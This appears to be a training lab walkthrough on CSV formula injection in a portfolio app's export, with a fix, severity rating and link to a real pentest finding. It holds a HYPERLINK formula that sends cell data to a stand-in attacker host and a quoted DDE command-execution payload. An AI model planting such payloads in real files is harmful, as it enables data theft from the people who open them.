# Audit Trail: attacking the person who opens the export

**CSV formula injection · CWE-1236 · OWASP A05:2025 Injection**

Some bugs never touch the server that has them. CSV formula injection is one of
them. The web app writes a perfectly valid file, and the damage happens later,
on someone else's computer, inside their spreadsheet program. Bug bounty
programmes often rate it low or out of scope for that reason. I think that is a
mistake for any app whose exports go to accountants, auditors or finance teams,
which describes every money app.

## The target

Every holding in the lab can carry a free-text note. There is a CSV export of
your holdings, and an auditor who reviews that export in a spreadsheet when you
ask them to.

## Finding it

I set a harmless note and looked at the export:

```bash
curl -s -b jar -d 'holding_id=1&note=hello' http://127.0.0.1:8765/holdings/note
curl -s -b jar http://127.0.0.1:8765/export.csv
# id,symbol,name,units,price,note
# 1,VTI,Vanguard Total Stock Market ETF,41.0,287.12,hello
```

My text reaches the file unchanged. CSV has no types, so a spreadsheet decides
what each cell is when it opens the file. Any cell that starts with `=`, `+`,
`-` or `@` is treated as a formula. Some apps add tab and carriage return to that
list.

## Exploiting it

I planted a formula as the note and asked the auditor to take a look:

```bash
curl -s -b jar --data-urlencode 'holding_id=1' \
  --data-urlencode 'note==HYPERLINK("https://attacker.invalid/?"&A1,"Details")' \
  http://127.0.0.1:8765/holdings/note
curl -s -b jar -X POST http://127.0.0.1:8765/auditor
# The auditor's spreadsheet evaluated '=HYPERLINK(...)'. A formula can read the
# auditor's other open sheets; the one beside this export said: SSLAB{csv-…}
```

`HYPERLINK` builds a link out of other cells' values, so one click on "Details"
sends that data to the attacker. Older Excel builds also ran DDE payloads such
as `=cmd|' /C calc'!A0` after one warning dialog, which turned this into code
execution. The attacker never touched the victim's machine. The victim's own
software did the work.

## Why it worked

The server is correct by the CSV spec. The bug is trust: the export copies text
that one user controls into a cell that another user's program treats as code.

## The fix, and proving it

Neutralise any cell that a spreadsheet would read as a formula by prefixing it
with an apostrophe, which spreadsheets display as plain text:

```python
if isinstance(value, str) and value.startswith(("=", "+", "-", "@", "\t", "\r")):
    return "'" + value
```

The fix belongs in the export, not in the database, because it changes how the
data looks. With `--patch csv`, the auditor reports "Every cell was plain text."

## How I'd write it up

**Medium.** It needs a victim to open the file and usually to click or accept a
prompt, but the victim is exactly the person trusted with the most data.
Remediation: neutralise formula triggers in every spreadsheet-bound export, and
write exports owner-only.

## In the real StonkSmith

This one was real. It was finding SS-03 in my
[penetration test](../pentest-report.md#ss-03-csv-formula-injection-in-export):
`stonksmithdb export` copied scraped transaction descriptions straight into the
CSV, and a transaction description is text that anyone who sends you money gets
to choose. The fix is `inert()` in
[`helpers/db.py`](../../src/stonksmith/helpers/db.py), and
[`test_an_export_is_owner_only_and_inert_in_a_spreadsheet.py`](../../tests/test_an_export_is_owner_only_and_inert_in_a_spreadsheet.py)
holds it. The lab uses the same trigger list.

[← Vault Search](01-vault-search-sqli.md) ·
[Next: Report Card →](03-report-card-path-traversal.md) ·
[All walkthroughs](README.md)
